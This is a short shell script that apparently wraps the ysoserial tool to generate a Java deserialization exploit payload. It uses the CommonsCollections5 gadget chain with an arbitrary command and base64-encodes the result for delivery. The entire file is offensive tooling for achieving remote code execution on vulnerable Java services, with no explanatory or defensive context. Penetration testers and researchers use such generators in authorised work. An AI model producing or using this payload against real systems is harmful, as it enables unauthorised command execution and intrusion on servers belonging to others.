#!/bin/sh
gadget=CommonsCollections5
payload=$(ysoserial "$gadget" "$command")
printf '%s' "$payload" | base64
